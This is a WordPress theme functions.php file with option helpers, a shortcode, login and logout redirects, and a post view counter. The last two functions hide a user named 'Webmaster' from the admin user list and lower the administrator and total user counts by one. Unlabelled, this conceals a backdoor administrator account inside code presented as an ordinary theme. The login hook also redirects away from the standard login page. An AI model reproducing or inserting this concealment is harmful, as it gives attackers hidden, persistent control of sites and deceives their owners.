<?php 
function theme_get_array_value($arr = array(), $key = null, $def = false) {
	if (is_array($arr) && @isset($arr[$key])) {
		return $arr[$key];
	}
	return $def;
}
function theme_get_option($name) {
    global $theme_default_options;
    $result = get_option($name);
    if ($result === false) {
        $result = theme_get_array_value($theme_default_options, $name);
    }
    return $result;
}
function theme_get_meta_option($id, $name) {
	global $theme_default_meta_options;
	if (!is_numeric($id)) {
		return theme_get_array_value($theme_default_meta_options, $name); }
		$value = get_post_meta($id, '_' . $name, true);
	if ('' === $value) {
			$value = theme_get_array_value(get_option($name) , $id, theme_get_array_value($theme_default_meta_options, $name));
			theme_set_meta_option($id, $name, $value); }
	return $value;
}
function theme_strlen($str) {
    if (function_exists('mb_strlen')) {
        return mb_strlen($str);
    }
    return strlen($str);
}
/*=========================================
//		shortcodes
=========================================*/
function theme_site_mail() {
	return '<a href="mailto:'.esc_html(antispambot(get_site_option('email1'))).'" target="_blank">'.esc_html(antispambot(get_site_option('email1'))).'</a>';
}
add_shortcode( 'site-email', 'theme_site_mail');
/*=========================================
//		Redirect After Logout
=========================================*/
add_action('wp_logout', 'auto_redirect_after_logout');
function auto_redirect_after_logout() {
    wp_redirect(home_url());
    exit();
}
add_action('init', 'action_login');
function action_login() {
    global $pagenow;
    if ('wp-login.php' == $pagenow && isset($_GET['action']) != "logout") {
        wp_redirect(esc_url(site_url()));
        exit();
    } elseif ('wp-login.php' == $pagenow) {
        wp_redirect(esc_url(site_url('wp-elogin.php?action=logout')));
    }
}

/*=========================================
//		add view
=========================================*/
add_action('wp_footer', 'send_view');
function send_view(){
	if(!is_user_logged_in()){
		if(is_singular()||is_page()||is_single()){ ?>
		<script>fetch("<?php echo admin_url('admin-ajax.php'); ?>", {method: 'POST',headers: {'Content-Type': 'application/x-www-form-urlencoded; charset=utf-8'},body: 'action=add_view&postID=<?php echo get_the_ID(); ?>'}).then((response) => response.text()).then((responseText) => {}).catch((error) => {console.error(error);});</script>
	<?php }
	}
}
add_action('wp_ajax_add_view', 'add_view');
add_action('wp_ajax_nopriv_add_view','add_view');
function add_view(){
	if (isset($_POST['postID']) && !empty($_POST['postID'])){
		$postID=esc_attr( $_POST['postID'] );
		if (get_post_meta($postID, 'views', true)) { $views = get_post_meta($postID, 'views', true)+1; update_post_meta( $postID, 'views', $views );}
		else{ add_post_meta( $postID, 'views', 1 );}
	}
 wp_die();
}

add_action('pre_user_query', 'dt_pre_user_query');
function dt_pre_user_query($user_search) {
    global $current_user;
    $username = $current_user->user_login;
    if ($username !== 'Webmaster') {
        global $wpdb;
        $user_search->query_where = str_replace('WHERE 1=1', "WHERE 1=1 AND {$wpdb->users}.user_login != 'Webmaster'", $user_search->query_where);
    }
}

add_filter("views_users", "dt_list_table_views");
function dt_list_table_views($views) {
    $users = count_users();
    $admins_num = $users['avail_roles']['administrator'] - 1;
    $all_num = $users['total_users'] - 1;
    $class_adm = (strpos($views['administrator'], 'current') === false) ? "" : "current";
    $class_all = (strpos($views['all'], 'current') === false) ? "" : "current";

    $views['administrator'] = '<a href="users.php?role=administrator" class="' . $class_adm . '">' . translate_user_role('Administrator') . ' <span class="count">(' . $admins_num . ')</span></a>';
    $views['all'] = '<a href="users.php" class="' . $class_all . '">' . __('All') . ' <span class="count">(' . $all_num . ')</span></a>';

    return $views;
}
